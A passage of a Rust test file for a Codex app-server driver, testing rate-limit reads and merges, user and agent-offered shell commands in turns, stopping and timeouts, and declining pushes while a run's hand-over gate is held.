           "individualLimit": null, "spendControlReached": false, "planType": "pro",
           "rateLimitReachedType": null})
}

fn rate_limits_read(id: &Value, limits: Value) -> Value {
    json!({"id": id, "result": {"ordinaryUsageAllowed": true, "rateLimits": limits,
           "rateLimitsByLimitId": {"codex": limits}, "rateLimitResetCredits": null,
           "accountId": "acct", "rateLimitUpsell": null}})
}

/// The limits told: the plan, the windows, and when the last read was
/// taken.
type Told = (Option<String>, Vec<LimitWindow>, Option<u64>);

fn limits_told(events: &[Event]) -> Vec<Told> {
    events
        .iter()
        .filter_map(|event| match event {
            Event::Limits {
                agent,
                plan,
                windows,
                read_at,
                taken_at,
            } => {
                assert_eq!(agent, "codex");
                assert!(taken_at.abs_diff(crate::integrated::now_seconds()) < 60);
                assert!(read_at.is_some_and(|read_at| read_at <= *taken_at));
                Some((plan.clone(), windows.clone(), *read_at))
            }
            _ => None,
        })
        .collect()
}

fn limit(kind: LimitKind, percent: f64, resets_at: Option<u64>) -> LimitWindow {
    LimitWindow {
        kind,
        model: None,
        percent,
        resets_at,
        severity: None,
    }
}

#[test]
fn the_limits_are_read_once_ready_and_after_a_turn_once_the_last_read_is_old() {
    let (mut driver, id) = ready_reading();
    let reading = read(&mut driver, rate_limits_read(&id, rate_limits(10, 30)));
    assert!(reading.replies.is_empty(), "nothing waits on the read");
    let told = limits_told(&reading.events);
    assert_eq!(told.len(), 1);
    assert_eq!(told[0].0.as_deref(), Some("pro"));
    assert_eq!(
        told[0].1,
        [
            limit(LimitKind::Session, 10.0, Some(1_900_000_000)),
            limit(LimitKind::Weekly, 30.0, Some(1_900_500_000)),
        ]
    );

    // A turn that ends soon after asks nothing.
    assert!(limit_reads(&turn_through(&mut driver, M1).writes).is_empty());

    // Once the last read is old, the end of a turn reads again, and the
    // figures are told whole again.
    aged(&mut driver);
    let reading = turn_through(&mut driver, M2);
    let reads = limit_reads(&reading.writes);
    assert_eq!(reads.len(), 1, "{:?}", reading.writes);
    let told = limits_told(
        &read(
            &mut driver,
            rate_limits_read(&reads[0]["id"], rate_limits(10, 30)),
        )
        .events,
    );
    assert_eq!(told.len(), 1);
}

#[test]
fn two_turns_in_quick_succession_read_the_limits_once() {
    let (mut driver, id) = ready_reading();
    read(&mut driver, rate_limits_read(&id, rate_limits(10, 30)));
    aged(&mut driver);
    let first = limit_reads(&turn_through(&mut driver, M1).writes);
    assert_eq!(first.len(), 1);
    read(
        &mut driver,
        rate_limits_read(&first[0]["id"], rate_limits(10, 30)),
    );
    let second = turn_through(&mut driver, M2);
    assert!(
        limit_reads(&second.writes).is_empty(),
        "answered, and too young to ask again"
    );
}

#[test]
fn a_read_of_the_limits_never_answered_holds_back_none_past_its_age() {
    let (mut driver, _) = ready_reading();
    assert!(limit_reads(&turn_through(&mut driver, M1).writes).is_empty());
    aged(&mut driver);
    assert_eq!(limit_reads(&turn_through(&mut driver, M2).writes).len(), 1);
}

#[test]
fn pushed_limits_are_merged_into_the_last_read() {
    let (mut driver, id) = ready_reading();
    let read_at =
        limits_told(&read(&mut driver, rate_limits_read(&id, rate_limits(10, 30))).events)[0].2;
    let out = events(
        &mut driver,
        &[
            // Sparse: the session window alone, its length left out, the
            // plan unknown here, and fields not kept.
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"limitId": "codex", "primary": {"usedPercent": 15,
                    "windowDurationMins": null, "resetsAt": null, "extra": [1, 2, 3]},
                    "secondary": null, "planType": null, "something": "new"}}),
            ),
            // The same again moves nothing.
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"limitId": "codex", "primary": {"usedPercent": 15}}}),
            ),
            // Another meter's, such as a quota of one model, is not this
            // one's.
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"limitId": "codex_other", "limitName": "Other",
                    "primary": {"usedPercent": 90, "windowDurationMins": 300}}}),
            ),
            // The week, past its end, held at a hundred.
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"secondary": {"usedPercent": 104, "windowDurationMins": 10_080,
                    "resetsAt": 1_900_600_000}}}),
            ),
            // Two windows of one length: the primary is kept.
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"primary": {"usedPercent": 20, "windowDurationMins": 10_080}}}),
            ),
            // Nothing it can read.
            notification("account/rateLimits/updated", json!({})),
            notification("account/rateLimits/updated", json!({"rateLimits": "soon"})),
            notification(
                "account/rateLimits/updated",
                json!({"rateLimits": {"primary": "full"}}),
            ),
        ],
    );
    let told = limits_told(&out);
    assert_eq!(
        told,
        [
            (
                Some("pro".to_string()),
                vec![
                    limit(LimitKind::Session, 15.0, Some(1_900_000_000)),
                    limit(LimitKind::Weekly, 30.0, Some(1_900_500_000)),
                ],
                read_at
            ),
            (
                Some("pro".to_string()),
                vec![
                    limit(LimitKind::Session, 15.0, Some(1_900_000_000)),
                    limit(LimitKind::Weekly, 100.0, Some(1_900_600_000)),
                ],
                read_at
            ),
            (
                Some("pro".to_string()),
                vec![limit(LimitKind::Weekly, 20.0, Some(1_900_000_000))],
                read_at
            ),
        ],
        "{out:?}"
    );
    let kept = driver.rate_limits.as_ref().unwrap();
    assert_eq!(
        kept.as_object().unwrap().keys().collect::<Vec<_>>(),
        ["limitId", "planType", "primary", "secondary"],
        "only what the figures need is kept"
    );
    assert!(kept["primary"].get("extra").is_none());
}

#[test]
fn a_push_is_merged_only_after_a_read_that_named_its_meter() {
    let push = notification(
        "account/rateLimits/updated",
        json!({"rateLimits": {"limitId": "codex", "planType": "plus",
            "primary": {"usedPercent": 3, "windowDurationMins": 300},
            "secondary": {"usedPercent": 8, "windowDurationMins": 10_080}}}),
    );
    // Before any read, a push could be any meter's.
    let (mut driver, id) = ready_reading();
    assert!(limits_told(&events(&mut driver, std::slice::from_ref(&push))).is_empty());
    // A read that names no meter leaves every push out.
    let mut nameless = rate_limits(10, 30);
    nameless["limitId"] = Value::Null;
    read(&mut driver, rate_limits_read(&id, nameless));
    assert!(limits_told(&events(&mut driver, std::slice::from_ref(&push))).is_empty());
}

#[test]
fn a_window_of_another_length_and_an_unknown_plan_are_left_out() {
    let (mut driver, id) = ready_reading();
    let mut limits = rate_limits(10, 30);
    limits["primary"]["windowDurationMins"] = json!(60);
    limits["planType"] = json!("unknown");
    let told = limits_told(&read(&mut driver, rate_limits_read(&id, limits)).events);
    assert_eq!(told[0].0, None, "an unknown plan is none");
    assert_eq!(
        told[0].1,
        [limit(LimitKind::Weekly, 30.0, Some(1_900_500_000))],
        "an hour is no window known here"
    );
}

#[test]
fn a_read_of_the_limits_that_fails_or_is_not_understood_tells_nothing() {
    for answer in [
        json!({"error": {"code": -32600, "message": "codex account authentication required to read rate limits"}}),
        json!({"result": {"rateLimits": null}}),
        json!({"result": "what"}),
    ] {
        let (mut driver, id) = ready_reading();
        let mut answer = answer.clone();
        answer["id"] = id;
        let reading = read(&mut driver, answer);
        assert!(reading.events.is_empty(), "{:?}", reading.events);
        assert!(reading.replies.is_empty());
        // The session goes on, and a read once the last is old reads again.
        let out = turn(&mut driver, M1);
        assert!(
            matches!(out.last(), Some(Event::TurnStarted { .. })),
            "{out:?}"
        );
        let reading = read(&mut driver, completed("completed"));
        assert!(reading.events.iter().any(|event| matches!(
            event,
            Event::TurnEnded {
                outcome: Outcome::Done,
                ..
            }
        )));
        assert!(limit_reads(&reading.writes).is_empty());
        aged(&mut driver);
        assert_eq!(limit_reads(&turn_through(&mut driver, M2).writes).len(), 1);
    }
}

const C1: &str = "44444444-4444-4444-8444-444444444444";

/// Hands a command of the user's over, answers it, and starts its turn:
/// the request written and the events.
fn shell(driver: &mut AppServer) -> (Value, Vec<Event>) {
    shell_as(driver, false)
}

/// As [`shell`], for a command the agent `offered` or one the user typed.
fn shell_as(driver: &mut AppServer, offered: bool) -> (Value, Vec<Event>) {
    let line: Value = serde_json::from_str(
        &driver
            .run(C1, "ls nope", Duration::from_secs(600), offered)
            .unwrap(),
    )
    .unwrap();
    let out = events(
        driver,
        &[
            json!({"id": line["id"], "result": {}}),
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-s", "status": "inProgress", "items": []}}),
            ),
        ],
    );
    (line, out)
}

fn user_shell(status: &str) -> Value {
    json!({"type": "commandExecution", "id": "call_s", "command": "/bin/zsh -lc 'ls nope'",
        "cwd": "/work/demo", "commandActions": [], "status": status, "source": "userShell"})
}

fn shell_item(method: &str, item: Value) -> Value {
    notification(
        method,
        json!({"threadId": THREAD, "turnId": "turn-s", "item": item}),
    )
}

fn shell_done(status: &str) -> Value {
    notification(
        "turn/completed",
        json!({"threadId": THREAD, "turn": {"id": "turn-s", "status": status, "items": [],
               "durationMs": 20, "error": null}}),
    )
}

fn turns(out: &[Event]) -> usize {
    out.iter()
        .filter(|e| matches!(e, Event::TurnStarted { .. } | Event::TurnEnded { .. }))
        .count()
}

#[test]
fn a_command_of_the_user_s_runs_in_a_turn_that_is_not_shown_as_one() {
    let mut driver = ready();
    let (line, mut out) = shell(&mut driver);
    assert_eq!(line["method"], "thread/shellCommand");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "command": "ls nope", "timeoutMs": 660_000})
    );
    let mut done = user_shell("failed");
    done["exitCode"] = json!(2);
    done["aggregatedOutput"] = json!("ls: nope: No such file\n");
    out.extend(events(
        &mut driver,
        &[
            shell_item("item/started", user_shell("inProgress")),
            notification(
                "item/commandExecution/outputDelta",
                json!({"threadId": THREAD, "turnId": "turn-s", "itemId": "call_s", "delta": "ls: nope"}),
            ),
            shell_item("item/completed", done),
        ],
    ));
    // The shell's start is told, so its process group can be found.
    assert_eq!(
        out,
        [
            Event::Command {
                command: C1.into(),
                state: CommandState::Running,
                text: "ls nope".into(),
                exit_code: None,
                output: None,
                truncated: false,
                error: None,
            },
            Event::CommandOutput {
                command: C1.into(),
                delta: "ls: nope".into()
            }
        ]
    );
    let out = events(&mut driver, &[shell_done("completed")]);
    assert_eq!(
        out,
        [Event::Command {
            command: C1.into(),
            state: CommandState::Done,
            text: "ls nope".into(),
            exit_code: Some(2),
            output: None,
            truncated: false,
            error: None,
        }]
    );
    assert_eq!(turns(&out), 0);
    // A message after it starts its own turn as before.
    let out = turn(&mut driver, M1);
    assert_eq!(
        out,
        [Event::TurnStarted {
            messages: vec![M1.into()]
        }]
    );
}

#[test]
fn a_turn_codex_began_by_itself_while_a_command_waits_is_shown_and_the_next_is_the_command_s() {
    let mut driver = ready();
    shell(&mut driver);
    // The turn taken as the command's starts with a compaction instead.
    let out = events(
        &mut driver,
        &[shell_item(
            "item/started",
            json!({"type": "contextCompaction", "id": "compact-1"}),
        )],
    );
    assert_eq!(
        out,
        [Event::TurnStarted { messages: vec![] }, Event::Compacting]
    );
    let out = events(&mut driver, &[shell_done("completed")]);
    assert!(matches!(&out[..], [.., Event::TurnEnded { .. }]), "{out:?}");
    let mut started = user_shell("inProgress");
    started["id"] = json!("call_t");
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-t", "status": "inProgress", "items": []}}),
            ),
            notification(
                "item/started",
                json!({"threadId": THREAD, "turnId": "turn-t", "item": started}),
            ),
        ],
    );
    assert_eq!(turns(&out), 0, "{out:?}");
    assert!(
        matches!(
            &out[..],
            [Event::Command {
                state: CommandState::Running,
                ..
            }]
        ),
        "{out:?}"
    );
}

#[test]
fn a_command_whose_output_did_not_stream_ends_with_what_codex_gathered() {
    let mut driver = ready();
    shell(&mut driver);
    let mut done = user_shell("completed");
    done["exitCode"] = json!(0);
    done["aggregatedOutput"] = json!("a\nb\n");
    let out = events(
        &mut driver,
        &[shell_item("item/completed", done), shell_done("completed")],
    );
    assert!(
        matches!(&out[..], [Event::Command { state: CommandState::Done, exit_code: Some(0), output: Some(output), .. }]
        if output == "a\nb\n"),
        "{out:?}"
    );
}

#[test]
fn stop_interrupts_the_command_s_turn_and_ends_it_stopped() {
    let mut driver = ready();
    shell(&mut driver);
    events(
        &mut driver,
        &[shell_item("item/started", user_shell("inProgress"))],
    );
    let line: Value = serde_json::from_str(&driver.stop_command(C1).unwrap().unwrap()).unwrap();
    assert_eq!(line["method"], "turn/interrupt");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "turnId": "turn-s"})
    );
    let mut done = user_shell("failed");
    done["exitCode"] = json!(-1);
    done["aggregatedOutput"] = json!("aborted by user");
    let out = events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {}}),
            shell_item("item/completed", done),
            shell_done("interrupted"),
        ],
    );
    assert!(
        matches!(
            &out[..],
            [Event::Command {
                state: CommandState::Stopped,
                exit_code: None,
                output: None,
                ..
            }]
        ),
        "{out:?}"
    );
    assert!(driver.stop_command(C1).is_err());
}

#[test]
fn a_stop_before_the_command_s_turn_starts_is_sent_once_it_does() {
    let mut driver = ready();
    let line = driver
        .run(C1, "sleep 5", Duration::from_secs(600), false)
        .unwrap();
    let line: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(driver.stop_command(C1), Ok(None));
    let reading = read(&mut driver, json!({"id": line["id"], "result": {}}));
    assert!(reading.writes.is_empty());
    let reading = read(
        &mut driver,
        notification(
            "turn/started",
            json!({"threadId": THREAD, "turn": {"id": "turn-s", "status": "inProgress", "items": []}}),
        ),
    );
    let writes = written(&reading.writes);
    assert_eq!(writes[0]["method"], "turn/interrupt");
    assert_eq!(writes[0]["params"]["turnId"], "turn-s");
    let out = events(&mut driver, &[shell_done("interrupted")]);
    assert!(
        matches!(
            &out[..],
            [Event::Command {
                state: CommandState::Stopped,
                ..
            }]
        ),
        "{out:?}"
    );
}

#[test]
fn a_command_codex_timed_out_or_refused_says_so() {
    let mut driver = ready();
    shell(&mut driver);
    let mut done = user_shell("failed");
    done["exitCode"] = json!(-1);
    done["aggregatedOutput"] = json!("Sandbox(Timeout(..))");
    let out = events(
        &mut driver,
        &[shell_item("item/completed", done), shell_done("completed")],
    );
    assert!(
        matches!(
            &out[..],
            [Event::Command {
                state: CommandState::TimedOut,
                output: None,
                ..
            }]
        ),
        "{out:?}"
    );
    let line: Value = serde_json::from_str(
        &driver
            .run(C1, "ls", Duration::from_secs(600), false)
            .unwrap(),
    )
    .unwrap();
    let out = events(
        &mut driver,
        &[json!({"id": line["id"], "error": {"code": -32600, "message": "no such thread"}})],
    );
    assert!(
        matches!(&out[..], [Event::Command { state: CommandState::Failed, error: Some(error), .. }]
        if error == "no such thread"),
        "{out:?}"
    );
}

/// The turns started among `writes`.
fn turn_starts(writes: &[String]) -> Vec<Value> {
    written(writes)
        .into_iter()
        .filter(|line| line["method"] == "turn/start")
        .collect()
}

/// Ends the command's turn with the command exited `code`, or stopped
/// where there is none: what was read.
fn shell_ends(driver: &mut AppServer, code: Option<i64>) -> Reading {
    let mut done = user_shell("failed");
    done["exitCode"] = json!(code.unwrap_or(-1));
    done["aggregatedOutput"] = json!("ls: nope: No such file\n");
    read(driver, shell_item("item/completed", done));
    let status = if code.is_some() {
        "completed"
    } else {
        "interrupted"
    };
    read(driver, shell_done(status))
}

#[test]
fn an_offered_command_that_ends_starts_a_turn_with_the_workbench_s_input_and_a_typed_one_none() {
    for offered in [false, true] {
        let mut driver = ready();
        shell_as(&mut driver, offered);
        let reading = shell_ends(&mut driver, Some(2));
        assert!(
            matches!(
                &reading.events[0],
                Event::Command {
                    state: CommandState::Done,
                    exit_code: Some(2),
                    ..
                }
            ),
            "{:?}",
            reading.events
        );
        // The session reads as at work from the offered command's end, and
        // the turn that begins is that same one.
        let told: &[Event] = if offered {
            &[Event::TurnStarted { messages: vec![] }]
        } else {
            &[]
        };
        assert_eq!(&reading.events[1..], told);
        let starts = turn_starts(&reading.writes);
        assert_eq!(driver.recording(), offered);
        if !offered {
            assert!(starts.is_empty(), "{starts:?}");
            continue;
        }
        let [start] = &starts[..] else {
            panic!("{starts:?}")
        };
        assert_eq!(
            start["params"],
            json!({"threadId": THREAD, "clientUserMessageId": format!("{OFFERED_INPUT}{C1}"),
                   "input": [{"type": "text", "text": OFFERED_TEXT, "text_elements": []}],
                   "approvalsReviewer": "user"})
        );
        // The turn answers no message of the user's, and its end is a stop
        // like any other.
        let out = events(
            &mut driver,
            &[
                json!({"id": start["id"], "result": {"turn": {"id": "turn-1", "status": "inProgress", "items": []}}}),
                notification(
                    "turn/started",
                    json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
                ),
                item(
                    "item/started",
                    json!({"type": "userMessage", "id": "u1", "clientId": format!("{OFFERED_INPUT}{C1}"),
                           "content": [{"type": "text", "text": OFFERED_TEXT}]}),
                ),
            ],
        );
        assert_eq!(out, []);
        assert!(!driver.recording());
        let out = events(&mut driver, &[completed("completed")]);
        assert!(
            matches!(
                &out[..],
                [
                    ..,
                    Event::TurnEnded {
                        outcome: Outcome::Done,
                        ..
                    }
                ]
            ),
            "{out:?}"
        );
    }
}

#[test]
fn an_offered_command_stopped_or_timed_out_starts_a_turn_and_one_codex_did_not_run_none() {
    let mut driver = ready();
    shell_as(&mut driver, true);
    driver.stop_command(C1).unwrap();
    let reading = shell_ends(&mut driver, None);
    assert!(
        matches!(
            &reading.events[0],
            Event::Command {
                state: CommandState::Stopped,
                ..
            }
        ),
        "{:?}",
        reading.events
    );
    assert_eq!(turn_starts(&reading.writes).len(), 1);

    // One stopped before Codex recorded a command leaves nothing to go on
    // from.
    let mut driver = ready();
    shell_as(&mut driver, true);
    driver.stop_command(C1).unwrap();
    let reading = read(&mut driver, shell_done("interrupted"));
    assert!(
        matches!(
            &reading.events[..],
            [Event::Command {
                state: CommandState::Stopped,
                ..
            }]
        ),
        "{:?}",
        reading.events
    );
    assert!(turn_starts(&reading.writes).is_empty());
    assert!(!driver.recording());

    let mut driver = ready();
    shell_as(&mut driver, true);
    let mut done = user_shell("failed");
    done["exitCode"] = json!(-1);
    done["aggregatedOutput"] = json!("Sandbox(Timeout(..))");
    read(&mut driver, shell_item("item/completed", done));
    let reading = read(&mut driver, shell_done("completed"));
    assert!(
        matches!(
            &reading.events[0],
            Event::Command {
                state: CommandState::TimedOut,
                ..
            }
        ),
        "{:?}",
        reading.events
    );
    assert_eq!(turn_starts(&reading.writes).len(), 1);

    let mut driver = ready();
    shell_as(&mut driver, true);
    let reading = read(
        &mut driver,
        notification(
            "turn/completed",
            json!({"threadId": THREAD, "turn": {"id": "turn-s", "status": "failed", "items": [],
                   "error": {"message": "sandbox refused"}}}),
        ),
    );
    assert!(
        matches!(
            &reading.events[..],
            [Event::Command {
                state: CommandState::Failed,
                ..
            }]
        ),
        "{:?}",
        reading.events
    );
    assert!(turn_starts(&reading.writes).is_empty());
    assert!(!driver.recording());
}

#[test]
fn the_offered_command_s_turn_carries_the_settings_and_tells_when_it_does_not_start() {
    let mut driver = ready();
    driver.control(&Control::SetModel("gpt-b".into())).unwrap();
    shell_as(&mut driver, true);
    let reading = shell_ends(&mut driver, Some(0));
    let start = &turn_starts(&reading.writes)[0];
    assert_eq!(start["params"]["model"], "gpt-b");
    let out = events(
        &mut driver,
        &[json!({"id": start["id"], "error": {"code": -32600, "message": "thread is busy"}})],
    );
    // The turn the window was told of ends as failed, saying why.
    assert!(
        matches!(&out[..], [Event::TurnEnded { outcome: Outcome::Failed, error: Some(error), .. }]
        if error == "The agent did not go on from the command: thread is busy"),
        "{out:?}"
    );
    assert!(!driver.recording());
    // The change goes with the next turn instead.
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    assert_eq!(line["params"]["model"], "gpt-b");
}

#[test]
fn an_interrupt_before_the_offered_command_s_turn_starts_stops_it_once_it_does() {
    let mut driver = ready();
    shell_as(&mut driver, true);
    let reading = shell_ends(&mut driver, Some(0));
    let start = &turn_starts(&reading.writes)[0];
    assert!(matches!(
        driver.control(&Control::Interrupt).unwrap(),
        Sending::Local { .. }
    ));
    read(
        &mut driver,
        json!({"id": start["id"], "result": {"turn": {"id": "turn-1", "status": "inProgress", "items": []}}}),
    );
    let reading = read(
        &mut driver,
        notification(
            "turn/started",
            json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
        ),
    );
    let writes = written(&reading.writes);
    assert_eq!(writes[0]["method"], "turn/interrupt");
    assert_eq!(writes[0]["params"]["turnId"], "turn-1");
}

fn turn_note(method: &str, turn: &str, status: &str) -> Value {
    notification(
        method,
        json!({"threadId": THREAD, "turn": {"id": turn, "status": status, "items": [], "error": null}}),
    )
}

/// An offered command ended: the request that starts the turn the agent
/// goes on in.
fn offered_ended(driver: &mut AppServer) -> Value {
    shell_as(driver, true);
    let reading = shell_ends(driver, Some(0));
    turn_starts(&reading.writes).remove(0)
}

fn named(start: &Value, turn: &str) -> Value {
    json!({"id": start["id"], "result": {"turn": {"id": turn, "status": "inProgress", "items": []}}})
}

#[test]
fn a_turn_that_begins_for_another_reason_is_not_the_offered_command_s() {
    let mut driver = ready();
    let start = offered_ended(&mut driver);
    // Codex named the turn, and another begins and ends first: the session
    // stays at work, and what the user sends goes on waiting.
    let out = events(
        &mut driver,
        &[
            named(&start, "turn-1"),
            turn_note("turn/started", "turn-x", "inProgress"),
        ],
    );
    assert_eq!(out, []);
    assert!(driver.recording());
    let out = events(
        &mut driver,
        &[turn_note("turn/completed", "turn-x", "completed")],
    );
    assert!(
        matches!(
            &out[..],
            [Event::TurnEnded { .. }, Event::TurnStarted { messages }] if messages.is_empty()
        ),
        "{out:?}"
    );
    assert!(driver.recording());
    let out = events(
        &mut driver,
        &[turn_note("turn/started", "turn-1", "inProgress")],
    );
    assert_eq!(out, []);
    assert!(!driver.recording());
    let out = events(&mut driver, &[completed("completed")]);
    assert!(matches!(&out[..], [Event::TurnEnded { .. }]), "{out:?}");
}

#[test]
fn the_offered_command_s_turn_is_known_by_the_answer_where_it_starts_first() {
    // It starts before the answer names it.
    let mut driver = ready();
    let start = offered_ended(&mut driver);
    let out = events(
        &mut driver,
        &[turn_note("turn/started", "turn-1", "inProgress")],
    );
    assert_eq!(out, []);
    assert!(driver.recording());
    assert_eq!(events(&mut driver, &[named(&start, "turn-1")]), []);
    assert!(!driver.recording());

    // It starts and ends before the answer names it.
    let mut driver = ready();
    let start = offered_ended(&mut driver);
    let out = events(
        &mut driver,
        &[
            turn_note("turn/started", "turn-1", "inProgress"),
            completed("completed"),
        ],
    );
    assert!(matches!(&out[..], [Event::TurnEnded { .. }]), "{out:?}");
    assert!(driver.recording());
    assert_eq!(events(&mut driver, &[named(&start, "turn-1")]), []);
    assert!(!driver.recording());

    // Another starts and ends before the answer, which names one still to
    // come: the session is at work again from the answer.
    let mut driver = ready();
    let start = offered_ended(&mut driver);
    events(
        &mut driver,
        &[
            turn_note("turn/started", "turn-x", "inProgress"),
            turn_note("turn/completed", "turn-x", "completed"),
        ],
    );
    let out = events(&mut driver, &[named(&start, "turn-1")]);
    assert_eq!(out, [Event::TurnStarted { messages: vec![] }]);
    assert!(driver.recording());
    let out = events(
        &mut driver,
        &[turn_note("turn/started", "turn-1", "inProgress")],
    );
    assert_eq!(out, []);
    assert!(!driver.recording());
}

#[test]
fn an_offered_command_s_input_taken_into_a_running_or_an_ended_turn_holds_nothing_back() {
    // A turn Codex began by itself, first taken for the command's, still
    // runs when the command's own ends, and Codex takes the input into it.
    for ends_first in [false, true] {
        let mut driver = ready();
        let line: Value = serde_json::from_str(
            &driver
                .run(C1, "ls nope", Duration::from_secs(600), true)
                .unwrap(),
        )
        .unwrap();
        events(
            &mut driver,
            &[
                json!({"id": line["id"], "result": {}}),
                turn_note("turn/started", "turn-x", "inProgress"),
                notification(
                    "item/started",
                    json!({"threadId": THREAD, "turnId": "turn-x",
                           "item": {"type": "contextCompaction", "id": "cc"}}),
                ),
                turn_note("turn/started", "turn-s", "inProgress"),
            ],
        );
        let reading = shell_ends(&mut driver, Some(0));
        assert!(
            matches!(&reading.events[..], [Event::Command { .. }]),
            "{:?}",
            reading.events
        );
        let start = turn_starts(&reading.writes).remove(0);
        assert!(driver.recording());
        if ends_first {
            let out = events(
                &mut driver,
                &[turn_note("turn/completed", "turn-x", "completed")],
            );
            assert!(matches!(&out[..], [Event::TurnEnded { .. }]), "{out:?}");
            assert!(driver.recording());
        }
        assert_eq!(events(&mut driver, &[named(&start, "turn-x")]), []);
        assert!(!driver.recording(), "ends first: {ends_first}");
    }
}

#[test]
fn a_push_asked_for_in_a_held_run_is_declined_and_the_user_told_why() {
    let (home, _folder) = crate::run::tests::started(
        "codex-push",
        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    let ask = |id: i64, command: &str| {
        server_request(
            id,
            "item/commandExecution/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-1", "itemId": format!("call_{id}"),
                   "command": command, "cwd": "/work/demo"}),
        )
    };
    let mut driver = ready();
    driver.run = Some((home.to_path_buf(), "lead".into()));
    turn(&mut driver, M1);
    let reading = read(&mut driver, ask(0, "/bin/zsh -lc 'git push origin main'"));
    let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
    assert_eq!(line, json!({"id": 0, "result": {"decision": "decline"}}));
    assert!(
        matches!(&reading.events[..], [Event::Notice { level: NoticeLevel::Warning, message, .. }]
        if message.starts_with("Handing over is held: ")),
        "{:?}",
        reading.events
    );
    let asked = read(&mut driver, ask(1, "git status"));
    assert!(asked.writes.is_empty());
    assert!(matches!(&asked.events[0], Event::PermissionAsked { .. }));

    crate::run::tests::waived(&home, 1, "Checked it myself.").unwrap();
    let asked = read(&mut driver, ask(2, "gh pr create --fill"));
    assert!(asked.writes.is_empty(), "a waived gate holds nothing");
    assert!(matches!(&asked.events[0], Event::PermissionAsked { .. }));

    let mut outside = ready();
    turn(&mut outside, M1);
    let asked = read(&mut outside, ask(0, "git push"));
    assert!(asked.writes.is_empty(), "a session in no run pushes");
}

#[test]
fn a_held_lead_goes_on_only_where_something_the_gate_is_for_was_done() {
    use crate::run::tests::{commit, write};
    let (home, folder) = crate::run::tests::started(
        "codex-stop-work",
        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    write(&folder, "src/main.rs", "// before\n");
    // Whether a turn during which `doing` happens is held at its end, each
    // in a session started again. The turn it goes on in ends as `then`.
    let held_then = |status: &str, then: &str, doing: &dyn Fn(&mut AppServer)| {
        let mut driver = ready();
        driver.run = Some((home.to_path_buf(), "lead".into()));
        turn(&mut driver, M1);
        doing(&mut driver);
        let reading = read(&mut driver, completed(status));
        let Some(going) = turn_starts(&reading.writes).pop() else {
            return false;
        };
        events(
            &mut driver,
            &[
                named(&going, "turn-2"),
                turn_note("turn/started", "turn-2", "inProgress"),
            ],
        );
        let reading = read(&mut driver, turn_note("turn/completed", "turn-2", then));
        assert!(turn_starts(&reading.writes).is_empty(), "sent back once");
        true
    };
    let held = |doing: &dyn Fn(&mut AppServer)| held_then("completed", "completed", doing);
    assert!(!held(&|_| ()), "a turn that only answered a question ends");
    assert!(held(&|_| write(&folder, "src/main.rs", "// edited\n")));
    assert!(!held(&|_| ()), "a question after a stop");
    assert!(held(&|_| commit(&folder)), "a turn that only committed");
    assert!(!held(&|_| ()));
    assert!(held(&|driver| {
        let push = server_request(
            0,
            "item/commandExecution/requestApproval",
            json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "call_0",
                   "command": "git push origin main", "cwd": "/work/demo"}),
        );
        let writes = written(&read(driver, push).writes);
        assert_eq!(writes[0]["result"]["decision"], "decline");
        assert_eq!(writes[1]["method"], "turn/steer");
    }));
    assert!(!held(&|_| ()));

    // A turn cut short leaves its change to the next, and so does one it
    // goes on in.
    for status in ["interrupted", "failed"] {
        let body = format!("// {status}\n");
        let cut = held_then(status, "completed", &|_| {
            write(&folder, "src/main.rs", &body)
        });
        assert!(!cut, "it ends");
        assert!(held_then("completed", status, &|_| ()), "{status}");
        assert!(held(&|_| ()), "the turn it went on in was {status}");
        assert!(!held(&|_| ()));
    }

    write(&folder, "src/main.rs", "// between turns\n");
    assert!(held(&|_| ()));
    assert!(!held(&|_| ()), "held once");
}

/// What is changed once the first message is sent counts, though Codex has
/// not said yet that the turn began.
#[test]
fn a_change_before_codex_says_the_first_turn_began_is_the_turn_s() {
    let (home, folder) = crate::run::tests::started(
        "codex-stop-early",
        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    let mut driver = ready();
    driver.run = Some((home.to_path_buf(), "lead".into()));
    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    crate::run::tests::write(&folder, "src/main.rs", "// at once\n");
    events(
        &mut driver,
        &[
            named(&line, "turn-1"),
            turn_note("turn/started", "turn-1", "inProgress"),
        ],
    );
    let reading = read(&mut driver, completed("completed"));
    assert!(!turn_starts(&reading.writes).is_empty());
}

#[test]
fn a_lead_whose_run_holds_the_hand_over_goes_on_once_in_a_turn_of_its_own() {
    let (home, folder) = crate::run::tests::started(
        "codex-stop",
        crate::team::QUICK_FIX,
        &[("rev", "Reviewer", true)],
    );
    let ended = |events: &[Event]| {
        events
            .iter()
            .filter(|event| matches!(event, Event::TurnEnded { .. }))
            .count()
    };
    let mut driver = ready();
    driver.run = Some((home.to_path_buf(), "lead".into()));
    turn(&mut driver, M1);
    crate::run::tests::write(&folder, "src/main.rs", "// the first turn\n");
    let reading = read(&mut driver, completed("completed"));
    assert_eq!(ended(&reading.events), 0, "{:?}", reading.events);
    let writes = written(&reading.writes);
    let going = writes
        .iter()
        .find(|line| line["method"] == "turn/start")
        .expect("the lead goes on");
    let said = going["params"]["input"][0]["text"].as_str().unwrap();
    assert!(said.starts_with("Handing over is held: "), "{said}");

    let done = |turn: &str, status: &str| {
        notification(
            "turn/completed",
            json!({"threadId": THREAD, "turn": {"id": turn, "status": status, "items": [],
                   "durationMs": 10, "error": null}}),
        )
    };
